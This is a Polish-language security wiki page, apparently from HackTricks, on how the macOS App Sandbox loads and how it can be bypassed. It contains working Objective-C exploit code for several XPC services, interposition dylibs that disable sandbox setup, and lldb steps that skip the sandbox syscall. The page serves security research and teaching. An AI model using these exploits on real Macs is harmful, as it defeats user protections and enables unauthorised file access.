# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>Debugowanie i omijanie piaskownicy macOS

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>Proces ładowania piaskownicy

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>Obraz: <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

Na poprzednim obrazie można zobaczyć **w jaki sposób ładowana jest piaskownica** podczas uruchamiania aplikacji z uprawnieniem **`com.apple.security.app-sandbox`** .

Kompilator dołączy `/usr/lib/libSystem.B.dylib` do pliku binarnego.

Następnie **`libSystem.B`** wywołuje kilka funkcji, aż **`xpc_pipe_routine`** prześle uprawnienia aplikacji do **`securityd`**. Securityd sprawdza, czy proces powinien zostać poddany kwarantannie w piaskownicy, a jeśli tak, umieszcza go w niej.\
Na koniec piaskownica zostaje aktywowana wywołaniem **`__sandbox_ms`**, które wywołuje **`__mac_syscall`**.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>Możliwe sposoby obejścia

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>Obejście atrybutu kwarantanny

Do **plików tworzonych przez procesy działające w piaskownicy** dodawany jest **atrybut kwarantanny** , aby zapobiec ucieczce z piaskownicy: jeśli upuścisz nową aplikację i spróbujesz ją uruchomić, flaga kwarantanny ją zablokuje. Dlatego **jeśli możesz upuścić plik lub folder *bez* atrybutu kwarantanny, możesz uciec z piaskownicy App Sandbox** — wystarczy upuścić pakiet `.app` i uruchomić go poleceniem `open`, ponieważ nowo uruchomiony proces działa w ramach LaunchServices, a nie w Twojej piaskownicy.

Niezawodnym sposobem na **upuszczenie pliku bez kwarantanny** jest poproszenie **innego procesu o utworzenie go za Ciebie**. Jak opisuje Mickey Jin w artykule [**Nowa era ucieczek z piaskownicy macOS**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), **App Sandbox** oznacza upuszczane pliki kwarantanną, ale **usługi XPC działające w piaskownicy usług tego nie robią**. Można więc wykorzystać kilka nieuwierzytelnionych usług XPC jako mechanizm „prania kwarantanny”:<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) i **CVE-2023-32414** (`ArchiveService`): rozpakowują archiwum przekazane przez aplikację działającą w piaskownicy do wybranej lokalizacji, **nie przenosząc atrybutu kwarantanny** na rozpakowaną zawartość.
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): podatność typu path traversal w `submitSignpostDataWithConfig:` umożliwiała tworzenie **dowolnych katalogów bez kwarantanny**, co wystarczało do zbudowania całej struktury pakietu `.app` poza kontenerem.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): dołącza obraz DMG objęty kwarantanną, **nie obejmując kwarantanną wynikowego urządzenia**, dzięki czemu aplikacje na zamontowanym woluminie można uruchomić.

> [!TIP]
> Rozpakowywanie zwykle **usuwa bit uprawnienia do wykonywania**. Obejście zastosowane w CVE-2023-27944 polegało na umieszczeniu jako głównego pliku wykonywalnego pakietu **dowiązania symbolicznego** do istniejącego, podpisanego pliku binarnego systemu (np. `/System/Library/CoreServices/Automator Application Stub`), dzięki czemu można go uruchomić bez konieczności nadawania uprawnienia `+x` upuszczonemu plikowi.

> [!CAUTION]
> Działa to dlatego, że kontrola opiera się na **fladze elementu, który jest uruchamiany**: *„Gdy aplikacja lub inny kod wykonywalny jest uruchamiany z Findera lub interfejsu graficznego, macOS sprawdza jego flagę kwarantanny przed załadowaniem”*, i dopiero wtedy *„przekazuje go do Gatekeepera w celu przeprowadzenia pełnych kontroli bezpieczeństwa przy pierwszym uruchomieniu”* ([Objaśnienie: kwarantanna](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). Brak flagi na uruchamianym pakiecie oznacza brak kontroli Gatekeepera — i właśnie taki mechanizm zapewniają opisane wyżej CVE.<sup>[[5]](#references)</sup>
>
> Zauważ, że jeśli pakiet `.app` został już zatwierdzony do uruchomienia (ma atrybut kwarantanny z ustawioną flagą „zatwierdzono do uruchomienia”), można go również wykorzystać w ten sposób... z tym że nie można już zapisywać wewnątrz pakietów **`.app`** , chyba że masz jakieś uprzywilejowane uprawnienia TCC (których nie będziesz mieć w piaskownicy).

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Nadużywanie funkcji otwierania

W [**ostatnich przykładach obejścia piaskownicy Worda**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv) można zobaczyć, jak można nadużyć funkcji **`open`** CLI, aby ominąć piaskownicę.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>Agenty/demony uruchamiania

Nawet jeśli aplikacja **ma działać w piaskownicy** (`com.apple.security.app-sandbox`), można ominąć piaskownicę, jeśli aplikacja jest **uruchamiana z agenta uruchamiania** (`~/Library/LaunchAgents`), na przykład.\
Jak wyjaśniono w [**tym wpisie**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818), jeśli chcesz zapewnić trwałość działania aplikacji działającej w piaskownicy, możesz skonfigurować jej automatyczne uruchamianie jako LaunchAgent i być może wstrzyknąć złośliwy kod za pomocą zmiennych środowiskowych DyLib.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>Nadużywanie lokalizacji autostartu

Jeśli proces działający w piaskownicy może **zapisywać** w miejscu, z którego **później aplikacja działająca poza piaskownicą uruchomi plik binarny**, będzie mógł **wydostać się z piaskownicy, po prostu umieszczając** tam plik binarny. Dobrymi przykładami takich lokalizacji są `~/Library/LaunchAgents` lub `/System/Library/LaunchDaemons`.

W tym celu mogą być potrzebne nawet **2 kroki**: uruchomienie procesu z **mniej restrykcyjną piaskownicą** (`file-read*`, `file-write*`), który wykona twój kod zapisujący w miejscu, z którego zostanie on **uruchomiony poza piaskownicą**.

Zobacz tę stronę poświęconą **lokalizacjom autostartu**:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>Nadużywanie innych procesów

Jeśli z procesu działającego w piaskownicy możesz **przejąć kontrolę nad innymi procesami** działającymi w mniej restrykcyjnych piaskownicach (lub bez nich), będziesz mógł wydostać się do ich piaskownic:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>Dostępne systemowe i użytkownika usługi Mach

Piaskownica pozwala również komunikować się z określonymi **usługami Mach** za pośrednictwem XPC zdefiniowanych w profilu `application.sb`. Jeśli uda ci się **nadużyć** jednej z tych usług, możesz być w stanie **wydostać się z piaskownicy**.

Jak wskazano w [tym opisie](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), informacje o usługach Mach są przechowywane w pliku `/System/Library/xpc/launchd.plist`. Wszystkie systemowe i użytkownika usługi Mach można znaleźć, wyszukując w tym pliku `<string>System</string>` oraz `<string>User</string>`.<sup>[[4]](#references)</sup>

Ponadto można sprawdzić, czy usługa Mach jest dostępna dla aplikacji działającej w piaskownicy, wywołując `bootstrap_look_up`:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>Dostępne usługi Mach w domenie PID

Po raz pierwszy nadużyto tych usług Mach, aby [wydostać się z piaskownicy w tym opisie](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/). W tamtym czasie **wszystkie usługi XPC wymagane** przez aplikację i jej framework były widoczne w domenie PID aplikacji (są to usługi Mach, których `ServiceType` ma wartość `Application`).<sup>[[4]](#references)</sup>

Aby **nawiązać kontakt z usługą XPC w domenie PID**, wystarczy zarejestrować ją w aplikacji za pomocą wiersza takiego jak:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

Ponadto można znaleźć wszystkie usługi Mach typu **Application** , wyszukując `<string>Application</string>` w pliku `System/Library/xpc/launchd.plist`.

Innym sposobem znalezienia prawidłowych usług XPC jest sprawdzenie tych dostępnych w:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

W [**oryginalnym opisie**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) można znaleźć kilka przykładów nadużycia tej techniki; poniżej przedstawiono jednak kilka skróconych przykładów.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

Ta usługa zezwala na każde połączenie XPC, zawsze zwracając `YES`, a metoda `runTask:arguments:withReply:` wykonuje dowolne polecenie z dowolnymi parametrami.

Exploit był „tak prosty, jak”:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

Ta usługa XPC zezwalała każdemu klientowi na dostęp, zawsze zwracając `YES`, a metoda `createZipAtPath:hourThreshold:withReply:` przyjmowała ścieżkę do folderu i kompresowała go do pliku ZIP.

Dlatego można utworzyć fałszywą strukturę folderów aplikacji, skompresować ją, a następnie rozpakować i uruchomić, aby uciec z piaskownicy, ponieważ nowe pliki nie będą miały atrybutu kwarantanny.

Exploit wyglądał tak:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

Ta usługa XPC umożliwia przyznanie klientowi XPC dostępu do odczytu i zapisu pod dowolnym adresem URL za pomocą metody `extendAccessToURL:completion:`, która akceptowała każde połączenie. Ponieważ usługa XPC ma uprawnienia FDA, można nadużyć tych uprawnień, aby całkowicie ominąć TCC.

Exploit wyglądał tak:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>Kompilacja statyczna i dynamiczne linkowanie

[**W ramach tych badań**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/) odkryto dwa sposoby na ominięcie piaskownicy. Piaskownica jest stosowana z przestrzeni użytkownika podczas ładowania biblioteki **libSystem** . Gdyby plik binarny mógł uniknąć jej załadowania, nigdy nie zostałby objęty piaskownicą:<sup>[[2]](#references)</sup>

- Jeśli plik binarny byłby **w pełni skompilowany statycznie**, mógłby uniknąć ładowania tej biblioteki.
- Jeśli **plik binarny nie musiałby ładować żadnych bibliotek** (ponieważ linker również znajduje się w libSystem), nie musiałby ładować libSystem.

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode’y

Zwróć uwagę, że **nawet shellcode’y** w ARM64 muszą być linkowane z `libSystem.dylib`:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>Ograniczenia, które nie są dziedziczone

Jak wyjaśniono w **[bonusowej części tego opracowania](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** , ograniczenie piaskownicy takie jak:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

można ominąć, uruchamiając na przykład nowy proces:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

Oczywiście ten nowy proces nie odziedziczy uprawnień ani przywilejów procesu nadrzędnego.

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>Zastępowanie odziedziczonej piaskownicy atrybutami uruchamiania (starsze wersje macOS)

Zwykły proces potomny `posix_spawn()` dziedziczy piaskownicę procesu nadrzędnego. W kompilacjach macOS sprzed poprawki z lutego 2026 r. proces nadrzędny działający w piaskownicy mógł zamiast tego przekazać **wbudowaną nazwę profilu** do polityki MAC `Sandbox` za pośrednictwem `posix_spawnattr_setmacpolicyinfo_np()`. Proces potomny otrzymywał wtedy ten profil *zamiast* ograniczeń procesu nadrzędnego. Wbudowany profil `no-network` nadal zezwalał na dostęp do katalogu domowego użytkownika, więc proces potomny, taki jak `/bin/bash`, mógł operować na plikach, do których proces nadrzędny w App Sandbox nie miał dostępu. Różni się to od ścieżki [LaunchServices `open`](#not-inherited-restrictions), w której proces uruchamia osobna usługa. Ogólną ścieżkę przekazywania danych opisano w sekcji [Atrybuty uruchamiania specyficzne dla polityki MAC](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input).<sup>[[7]](#references)</sup>

Aby przetestować granicę na **podatnym, odizolowanym hoście macOS**, utwórz nieszkodliwy plik testowy w katalogu domowym, poza kontenerem aplikacji. Uruchom ten sam proces potomny z już izolowanego procesu nadrzędnego: najpierw za pomocą zwykłego `posix_spawn()`, a następnie z użyciem obiektu atrybutów uruchamiania Sandbox wybierającego `no-network`; porównaj, czy proces potomny może odczytać plik testowy. Poniższy fragment korzysta z prywatnej definicji `sandbox_spawnattr_t` i deklaracji funkcji z [przykładowego programu uruchamiającego](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec) Siguzy. Podczas integrowania go z aplikacją testową dodaj standardową obsługę błędów.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

Pomyślny wynik `posix_spawn()` nie dowodzi, że doszło do ucieczki: sprawdź **efektywny dostęp procesu potomnego do plików** w porównaniu ze zwykłym procesem potomnym. Załatane systemy odrzucają żądanie wbudowanego profilu przez wywołującego, który jest już objęty piaskownicą, chyba że ma on prywatne uprawnienie `com.apple.private.security.sandbox-spawnattrs`. Nie traktuj tego historycznego zachowania jako aktualnej metody obejścia zabezpieczeń.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>Uprawnienia

Pamiętaj, że niektóre **działania** mogą być **dozwolone przez piaskownicę** , jeśli aplikacja ma określone **uprawnienie**, na przykład:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>Obejście przez interpozycję

Więcej informacji o **interpozycji** znajdziesz w:


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>Interpozycja `_libsecinit_initializer` w celu uniemożliwienia działania piaskownicy

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>Interpozycja `__mac_syscall` w celu uniemożliwienia działania piaskownicy

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>Debugowanie i omijanie piaskownicy za pomocą lldb

Skompilujmy aplikację, która powinna działać w piaskownicy:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Następnie skompiluj aplikację:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> Aplikacja spróbuje **odczytać** plik **`~/Desktop/del.txt`**, na co **piaskownica nie pozwoli**.\
> Utwórz tam plik, ponieważ po ominięciu piaskownicy aplikacja będzie mogła go odczytać:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

Zdebugujmy aplikację, aby sprawdzić, kiedy ładowana jest piaskownica:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **Nawet po ominięciu piaskownicy TCC** zapyta użytkownika, czy chce zezwolić procesowi na odczyt plików z biurka

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Jonathan Levin — Apple Sandbox: głębiej w odmęty (slajdy HITB GSEC 2016)](http://newosxbook.com/files/HITSB.pdf)
- [2] [Saagar Jha — ucieczka z piaskownicy Mac App Store](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Jonathan Levin — Apple Sandbox: głębiej w odmęty (HITB GSEC 2016)](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Mickey Jin — nowa era ucieczek z piaskownicy macOS](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) (nieobjęte kwarantanną pliki dostarczane przez usługi XPC: CVE-2023-27944, CVE-2023-32414, CVE-2023-42977, CVE-2024-27864)
- [5] [The Eclectic Light Company – Objaśnienie: kwarantanna](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety – CVE-2023-26818 (Sandbox): obejście macOS TCC za pomocą Telegrama z użyciem wstrzykiwania DyLib (część 2)](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
